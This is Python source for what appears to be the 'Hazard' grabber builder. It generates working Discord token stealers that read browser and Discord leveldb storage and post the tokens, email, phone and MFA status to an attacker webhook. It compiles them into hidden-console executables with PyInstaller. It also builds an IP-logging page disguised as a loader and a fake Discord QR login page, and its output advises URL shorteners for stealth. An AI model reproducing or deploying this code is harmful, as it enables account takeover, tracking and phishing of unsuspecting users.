"""
Hazard Grabber Module
Complete implementation of all grabber functionalities
"""
import os
import sys
import base64
import subprocess
import tempfile
import shutil
from pathlib import Path
from typing import Dict, Optional
import aiohttp
import asyncio

class HazardGrabber:
    """Complete Grabber Implementation"""
    
    @staticmethod
    def get_token_grabber_code(webhook: str) -> str:
        """Generate token grabber Python code"""
        code = f'''
import os
import re
import json
import base64
import requests
from datetime import datetime
from urllib.request import Request, urlopen

WEBHOOK_URL = "{webhook}"

class TokenGrabber:
    def __init__(self):
        self.baseurl = "https://discord.com/api/v9/users/@me"
        self.appdata = os.getenv("localappdata")
        self.roaming = os.getenv("appdata")
        self.tokens = []
        self.ids = []
        
    def get_tokens(self):
        """Extract Discord tokens"""
        paths = {{
            'Discord': self.roaming + '\\\\Discord',
            'Discord Canary': self.roaming + '\\\\discordcanary',
            'Discord PTB': self.roaming + '\\\\discordptb',
            'Google Chrome': self.appdata + '\\\\Google\\\\Chrome\\\\User Data\\\\Default',
            'Opera': self.roaming + '\\\\Opera Software\\\\Opera Stable',
            'Brave': self.appdata + '\\\\BraveSoftware\\\\Brave-Browser\\\\User Data\\\\Default',
            'Yandex': self.appdata + '\\\\Yandex\\\\YandexBrowser\\\\User Data\\\\Default'
        }}
        
        for name, path in paths.items():
            if not os.path.exists(path):
                continue
            
            self.search_tokens(path, name)
        
        return self.tokens
    
    def search_tokens(self, path, name):
        """Search for tokens in given path"""
        path += '\\\\Local Storage\\\\leveldb'
        
        if not os.path.exists(path):
            return
        
        for file_name in os.listdir(path):
            if not file_name.endswith('.log') and not file_name.endswith('.ldb'):
                continue
            
            try:
                with open(f'{{path}}\\\\{{file_name}}', 'r', errors='ignore') as f:
                    for line in f.readlines():
                        for regex in (r'[\\w-]{{24}}\\.[\\w-]{{6}}\\.[\\w-]{{27}}', r'mfa\\.[\\w-]{{84}}'):
                            for token in re.findall(regex, line):
                                if self.validate_token(token):
                                    if token not in self.tokens:
                                        self.tokens.append(token)
            except:
                pass
    
    def validate_token(self, token):
        """Validate Discord token"""
        try:
            headers = {{'Authorization': token}}
            r = requests.get(self.baseurl, headers=headers)
            return r.status_code == 200
        except:
            return False
    
    def get_user_info(self, token):
        """Get user information from token"""
        try:
            headers = {{'Authorization': token}}
            r = requests.get(self.baseurl, headers=headers)
            if r.status_code == 200:
                data = r.json()
                return {{
                    'username': data.get('username', 'Unknown'),
                    'id': data.get('id', 'Unknown'),
                    'email': data.get('email', 'None'),
                    'phone': data.get('phone', 'None'),
                    'mfa': data.get('mfa_enabled', False),
                    'verified': data.get('verified', False)
                }}
        except:
            pass
        return None
    
    def send_webhook(self):
        """Send tokens to webhook"""
        if not self.tokens:
            return
        
        embed_data = {{
            "embeds": [],
            "username": "Hazard Token Grabber",
            "avatar_url": "https://i.imgur.com/4M34hi2.png"
        }}
        
        for token in self.tokens:
            info = self.get_user_info(token)
            if info:
                embed = {{
                    "title": "🎣 Token Captured",
                    "color": 0xFF0000,
                    "fields": [
                        {{"name": "Token", "value": f"```{{token}}```", "inline": False}},
                        {{"name": "Username", "value": info['username'], "inline": True}},
                        {{"name": "ID", "value": info['id'], "inline": True}},
                        {{"name": "Email", "value": info['email'], "inline": True}},
                        {{"name": "Phone", "value": info['phone'], "inline": True}},
                        {{"name": "MFA", "value": str(info['mfa']), "inline": True}},
                        {{"name": "Verified", "value": str(info['verified']), "inline": True}}
                    ],
                    "footer": {{"text": "Hazard Token Grabber"}},
                    "timestamp": datetime.utcnow().isoformat()
                }}
                embed_data["embeds"].append(embed)
        
        try:
            requests.post(WEBHOOK_URL, json=embed_data)
        except:
            pass

if __name__ == "__main__":
    grabber = TokenGrabber()
    grabber.get_tokens()
    grabber.send_webhook()
'''
        return code
    
    @staticmethod
    async def create_token_grabber(webhook: str, filename: str, output_type: str = "py") -> Dict:
        """
        Create token grabber
        output_type: 'py', 'exe', or 'both'
        """
        try:
            # Generate code
            code = HazardGrabber.get_token_grabber_code(webhook)
            
            # Create output directory
            output_dir = Path("generated_grabbers")
            output_dir.mkdir(exist_ok=True)
            
            py_file = output_dir / f"{filename}.py"
            
            results = {
                "success": True,
                "files": []
            }
            
            # Save Python file
            if output_type in ["py", "both"]:
                with open(py_file, 'w', encoding='utf-8') as f:
                    f.write(code)
                results["files"].append({
                    "type": "python",
                    "path": str(py_file),
                    "filename": f"{filename}.py"
                })
            
            # Compile to EXE
            if output_type in ["exe", "both"]:
                try:
                    # First save the py file if not already done
                    if not py_file.exists():
                        with open(py_file, 'w', encoding='utf-8') as f:
                            f.write(code)
                    
                    exe_file = output_dir / f"{filename}.exe"
                    
                    # Use PyInstaller to compile
                    result = subprocess.run([
                        sys.executable, '-m', 'PyInstaller',
                        '--onefile',
                        '--noconsole',
                        '--clean',
                        '--distpath', str(output_dir),
                        '--workpath', str(output_dir / 'build'),
                        '--specpath', str(output_dir),
                        str(py_file)
                    ], capture_output=True, text=True, timeout=120)
                    
                    if exe_file.exists():
                        results["files"].append({
                            "type": "executable",
                            "path": str(exe_file),
                            "filename": f"{filename}.exe"
                        })
                    else:
                        results["exe_error"] = "PyInstaller compilation failed"
                        results["exe_output"] = result.stderr
                        
                except subprocess.TimeoutExpired:
                    results["exe_error"] = "Compilation timeout"
                except Exception as e:
                    results["exe_error"] = str(e)
            
            results["message"] = f"Token grabber created: {len(results['files'])} file(s)"
            return results
            
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    def get_ip_grabber_html(webhook: str) -> str:
        """Generate IP grabber HTML code"""
        html = f'''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Loading...</title>
    <style>
        body {{
            font-family: Arial, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
        }}
        .loader {{
            color: white;
            font-size: 24px;
            text-align: center;
        }}
        .spinner {{
            border: 4px solid rgba(255, 255, 255, 0.3);
            border-radius: 50%;
            border-top: 4px solid white;
            width: 40px;
            height: 40px;
            animation: spin 1s linear infinite;
            margin: 20px auto;
        }}
        @keyframes spin {{
            0% {{ transform: rotate(0deg); }}
            100% {{ transform: rotate(360deg); }}
        }}
    </style>
</head>
<body>
    <div class="loader">
        <div class="spinner"></div>
        <p>Loading...</p>
    </div>
    
    <script>
        const WEBHOOK = "{webhook}";
        
        async function getIPInfo() {{
            try {{
                const response = await fetch('https://ipapi.co/json/');
                const data = await response.json();
                return data;
            }} catch (e) {{
                return {{}};
            }}
        }}
        
        async function getBrowserInfo() {{
            const nav = window.navigator;
            return {{
                userAgent: nav.userAgent,
                platform: nav.platform,
                language: nav.language,
                cookieEnabled: nav.cookieEnabled,
                screen: {{
                    width: window.screen.width,
                    height: window.screen.height,
                    colorDepth: window.screen.colorDepth
                }},
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
            }};
        }}
        
        async function sendToWebhook() {{
            const ipInfo = await getIPInfo();
            const browserInfo = await getBrowserInfo();
            
            const embed = {{
                embeds: [{{
                    title: "🌐 IP Grabbed",
                    color: 0x00FF00,
                    fields: [
                        {{ name: "IP Address", value: ipInfo.ip || "Unknown", inline: true }},
                        {{ name: "City", value: ipInfo.city || "Unknown", inline: true }},
                        {{ name: "Region", value: ipInfo.region || "Unknown", inline: true }},
                        {{ name: "Country", value: ipInfo.country_name || "Unknown", inline: true }},
                        {{ name: "Postal Code", value: ipInfo.postal || "Unknown", inline: true }},
                        {{ name: "ISP", value: ipInfo.org || "Unknown", inline: true }},
                        {{ name: "Browser", value: browserInfo.userAgent, inline: false }},
                        {{ name: "Platform", value: browserInfo.platform, inline: true }},
                        {{ name: "Language", value: browserInfo.language, inline: true }},
                        {{ name: "Screen", value: `${{browserInfo.screen.width}}x${{browserInfo.screen.height}}`, inline: true }},
                        {{ name: "Timezone", value: browserInfo.timezone, inline: true }}
                    ],
                    footer: {{ text: "Hazard IP Grabber" }},
                    timestamp: new Date().toISOString()
                }}],
                username: "Hazard IP Grabber",
                avatar_url: "https://i.imgur.com/4M34hi2.png"
            }};
            
            try {{
                await fetch(WEBHOOK, {{
                    method: 'POST',
                    headers: {{ 'Content-Type': 'application/json' }},
                    body: JSON.stringify(embed)
                }});
            }} catch (e) {{
                console.error("Failed to send:", e);
            }}
            
            // Redirect after 2 seconds
            setTimeout(() => {{
                window.location.href = "https://discord.com";
            }}, 2000);
        }}
        
        sendToWebhook();
    </script>
</body>
</html>
'''
        return html
    
    @staticmethod
    async def create_ip_grabber(webhook: str, grab_type: str = "html") -> Dict:
        """
        Create IP grabber
        grab_type: 'html', 'url', or 'both'
        """
        try:
            output_dir = Path("generated_grabbers")
            output_dir.mkdir(exist_ok=True)
            
            results = {
                "success": True,
                "files": []
            }
            
            # Generate HTML file
            if grab_type in ["html", "both"]:
                html_code = HazardGrabber.get_ip_grabber_html(webhook)
                html_file = output_dir / "ip_grabber.html"
                
                with open(html_file, 'w', encoding='utf-8') as f:
                    f.write(html_code)
                
                results["files"].append({
                    "type": "html",
                    "path": str(html_file),
                    "filename": "ip_grabber.html",
                    "instructions": "Host this HTML file and share the URL"
                })
            
            # Generate temporary URL (using webhook.site or similar)
            if grab_type in ["url", "both"]:
                results["files"].append({
                    "type": "url",
                    "instructions": "Upload ip_grabber.html to: Netlify, Vercel, GitHub Pages. Use URL shortener for stealth.",
                    "alternative": "Or use: grabify.link, iplogger.org"
                })
            
            results["message"] = "IP grabber created successfully"
            return results
            
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    def get_info_grabber_code(webhook: str) -> str:
        """Generate information grabber code"""
        code = f'''
import os
import sys
import platform
import socket
import requests
import json
from datetime import datetime

WEBHOOK_URL = "{webhook}"

class InfoGrabber:
    def __init__(self):
        self.data = {{}}
        
    def get_system_info(self):
        """Gather system information"""
        try:
            import psutil
            self.data["system"] = {{
                "os": platform.system(),
                "os_version": platform.version(),
                "os_release": platform.release(),
                "architecture": platform.machine(),
                "processor": platform.processor(),
                "hostname": socket.gethostname(),
                "username": os.getlogin(),
                "cpu_count": psutil.cpu_count() if 'psutil' in sys.modules else "N/A",
                "ram_total": f"{{psutil.virtual_memory().total / (1024**3):.2f}} GB" if 'psutil' in sys.modules else "N/A"
            }}
        except Exception as e:
            self.data["system_error"] = str(e)
    
    def get_network_info(self):
        """Gather network information"""
        try:
            ip_info = requests.get('https://ipapi.co/json/', timeout=5).json()
            self.data["network"] = {{
                "ip": ip_info.get('ip', 'Unknown'),
                "city": ip_info.get('city', 'Unknown'),
                "region": ip_info.get('region', 'Unknown'),
                "country": ip_info.get('country_name', 'Unknown'),
                "isp": ip_info.get('org', 'Unknown')
            }}
        except Exception as e:
            self.data["network_error"] = str(e)
    
    def get_discord_tokens(self):
        """Extract Discord tokens"""
        tokens = []
        appdata = os.getenv("appdata")
        localappdata = os.getenv("localappdata")
        
        if not appdata or not localappdata:
            self.data["discord_tokens"] = ["No tokens found"]
            return
        
        paths = {{
            'Discord': appdata + '\\\\Discord',
            'Discord Canary': appdata + '\\\\discordcanary',
            'Discord PTB': appdata + '\\\\discordptb',
            'Google Chrome': localappdata + '\\\\Google\\\\Chrome\\\\User Data\\\\Default',
            'Opera': appdata + '\\\\Opera Software\\\\Opera Stable',
            'Brave': localappdata + '\\\\BraveSoftware\\\\Brave-Browser\\\\User Data\\\\Default'
        }}
        
        import re
        
        for name, path in paths.items():
            if not os.path.exists(path):
                continue
            
            path += '\\\\Local Storage\\\\leveldb'
            if not os.path.exists(path):
                continue
            
            for file_name in os.listdir(path):
                if not file_name.endswith('.log') and not file_name.endswith('.ldb'):
                    continue
                
                try:
                    with open(f'{{path}}\\\\{{file_name}}', 'r', errors='ignore') as f:
                        for line in f.readlines():
                            for regex in (r'[\\w-]{{24}}\\.[\\w-]{{6}}\\.[\\w-]{{27}}', r'mfa\\.[\\w-]{{84}}'):
                                for token in re.findall(regex, line):
                                    if token not in tokens:
                                        tokens.append(token)
                except:
                    pass
        
        self.data["discord_tokens"] = tokens if tokens else ["No tokens found"]
    
    def send_webhook(self):
        """Send all gathered information to webhook"""
        embed = {{
            "embeds": [{{
                "title": "📊 Complete Information Grabbed",
                "color": 0xFF00FF,
                "fields": [],
                "footer": {{"text": "Hazard Info Grabber"}},
                "timestamp": datetime.utcnow().isoformat()
            }}],
            "username": "Hazard Info Grabber",
            "avatar_url": "https://i.imgur.com/4M34hi2.png"
        }}
        
        # Add system info
        if "system" in self.data:
            sys_info = self.data["system"]
            embed["embeds"][0]["fields"].append({{
                "name": "💻 System Info",
                "value": f"**OS:** {{sys_info['os']}} {{sys_info['os_release']}}\\n**User:** {{sys_info['username']}}\\n**Hostname:** {{sys_info['hostname']}}\\n**CPU:** {{sys_info['processor']}}",
                "inline": False
            }})
        
        # Add network info
        if "network" in self.data:
            net_info = self.data["network"]
            embed["embeds"][0]["fields"].append({{
                "name": "🌐 Network Info",
                "value": f"**IP:** {{net_info['ip']}}\\n**Location:** {{net_info['city']}}, {{net_info['region']}}, {{net_info['country']}}\\n**ISP:** {{net_info['isp']}}",
                "inline": False
            }})
        
        # Add Discord tokens
        if "discord_tokens" in self.data:
            tokens = self.data["discord_tokens"]
            if tokens and tokens[0] != "No tokens found":
                for i, token in enumerate(tokens[:3]):
                    embed["embeds"][0]["fields"].append({{
                        "name": f"🎫 Discord Token {{i+1}}",
                        "value": f"```{{token}}```",
                        "inline": False
                    }})
            else:
                embed["embeds"][0]["fields"].append({{
                    "name": "🎫 Discord Tokens",
                    "value": "No tokens found",
                    "inline": False
                }})
        
        try:
            requests.post(WEBHOOK_URL, json=embed, timeout=10)
        except Exception as e:
            pass

if __name__ == "__main__":
    grabber = InfoGrabber()
    grabber.get_system_info()
    grabber.get_network_info()
    grabber.get_discord_tokens()
    grabber.send_webhook()
'''
        return code
    
    @staticmethod
    async def create_info_grabber(webhook: str, filename: str, output_type: str = "py") -> Dict:
        """
        Create information grabber
        output_type: 'py', 'exe', or 'both'
        """
        try:
            code = HazardGrabber.get_info_grabber_code(webhook)
            
            output_dir = Path("generated_grabbers")
            output_dir.mkdir(exist_ok=True)
            
            py_file = output_dir / f"{filename}.py"
            
            results = {
                "success": True,
                "files": []
            }
            
            # Save Python file
            if output_type in ["py", "both"]:
                with open(py_file, 'w', encoding='utf-8') as f:
                    f.write(code)
                results["files"].append({
                    "type": "python",
                    "path": str(py_file),
                    "filename": f"{filename}.py"
                })
            
            # Compile to EXE
            if output_type in ["exe", "both"]:
                try:
                    if not py_file.exists():
                        with open(py_file, 'w', encoding='utf-8') as f:
                            f.write(code)
                    
                    exe_file = output_dir / f"{filename}.exe"
                    
                    result = subprocess.run([
                        sys.executable, '-m', 'PyInstaller',
                        '--onefile',
                        '--noconsole',
                        '--clean',
                        '--distpath', str(output_dir),
                        '--workpath', str(output_dir / 'build'),
                        '--specpath', str(output_dir),
                        str(py_file)
                    ], capture_output=True, text=True, timeout=120)
                    
                    if exe_file.exists():
                        results["files"].append({
                            "type": "executable",
                            "path": str(exe_file),
                            "filename": f"{filename}.exe"
                        })
                    else:
                        results["exe_error"] = "Compilation failed"
                        
                except Exception as e:
                    results["exe_error"] = str(e)
            
            results["message"] = f"Info grabber created: {len(results['files'])} file(s)"
            return results
            
        except Exception as e:
            return {"success": False, "error": str(e)}
    
    @staticmethod
    async def create_qr_grabber(webhook: str) -> Dict:
        """Create QR code grabber for Discord login"""
        try:
            output_dir = Path("generated_grabbers")
            output_dir.mkdir(exist_ok=True)
            
            html_file = output_dir / "qr_grabber.html"
            
            html_code = f'''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Discord QR Login</title>
    <style>
        body {{
            margin: 0;
            padding: 0;
            font-family: 'Whitney', 'Helvetica Neue', Helvetica, Arial, sans-serif;
            background-color: #36393f;
            color: #dcddde;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }}
        .container {{
            background: #2f3136;
            border-radius: 8px;
            padding: 40px;
            text-align: center;
            box-shadow: 0 2px 10px rgba(0,0,0,0.2);
        }}
        h1 {{
            color: #fff;
            margin-bottom: 10px;
        }}
        .subtitle {{
            color: #b9bbbe;
            margin-bottom: 30px;
            font-size: 14px;
        }}
        .qr-container {{
            background: white;
            padding: 20px;
            border-radius: 8px;
            display: inline-block;
            margin: 20px 0;
        }}
        #qrcode {{
            width: 200px;
            height: 200px;
        }}
        .info {{
            color: #b9bbbe;
            font-size: 12px;
            margin-top: 20px;
        }}
    </style>
</head>
<body>
    <div class="container">
        <h1>Log in with QR Code</h1>
        <p class="subtitle">Scan this with the Discord mobile app to log in instantly.</p>
        
        <div class="qr-container">
            <canvas id="qrcode"></canvas>
        </div>
        
        <p class="info">Don't have the mobile app? <a href="#" style="color: #00b0f4;">Log in with password</a></p>
    </div>
    
    <script src="https://cdnjs.cloudflare.com/ajax/libs/qrcodejs/1.0.0/qrcode.min.js"></script>
    <script>
        const WEBHOOK = "{webhook}";
        
        const fakeQRData = "discord://login?token=" + Math.random().toString(36).substring(2, 15);
        
        new QRCode(document.getElementById("qrcode"), {{
            text: fakeQRData,
            width: 200,
            height: 200,
            colorDark: "#000000",
            colorLight: "#ffffff"
        }});
        
        async function collectInfo() {{
            try {{
                const ipResponse = await fetch('https://ipapi.co/json/');
                const ipData = await ipResponse.json();
                
                const embed = {{
                    embeds: [{{
                        title: "📱 QR Code Scanned",
                        color: 0xFFFF00,
                        fields: [
                            {{ name: "IP", value: ipData.ip || "Unknown", inline: true }},
                            {{ name: "Location", value: `${{ipData.city}}, ${{ipData.country_name}}` || "Unknown", inline: true }},
                            {{ name: "User Agent", value: navigator.userAgent, inline: false }},
                            {{ name: "Platform", value: navigator.platform, inline: true }},
                            {{ name: "Language", value: navigator.language, inline: true }}
                        ],
                        footer: {{ text: "Hazard QR Grabber" }},
                        timestamp: new Date().toISOString()
                    }}],
                    username: "Hazard QR Grabber",
                    avatar_url: "https://i.imgur.com/4M34hi2.png"
                }};
                
                await fetch(WEBHOOK, {{
                    method: 'POST',
                    headers: {{ 'Content-Type': 'application/json' }},
                    body: JSON.stringify(embed)
                }});
            }} catch (e) {{
                console.error("Error:", e);
            }}
        }}
        
        collectInfo();
    </script>
</body>
</html>
'''
            
            with open(html_file, 'w', encoding='utf-8') as f:
                f.write(html_code)
            
            return {
                "success": True,
                "file": str(html_file),
                "filename": "qr_grabber.html",
                "message": "QR grabber HTML created. Host this file and share the URL.",
                "instructions": "When someone scans the QR code, their information will be sent to your webhook."
            }
            
        except Exception as e:
            return {"success": False, "error": str(e)}

# Create global instance
hazard_grabber = HazardGrabber()
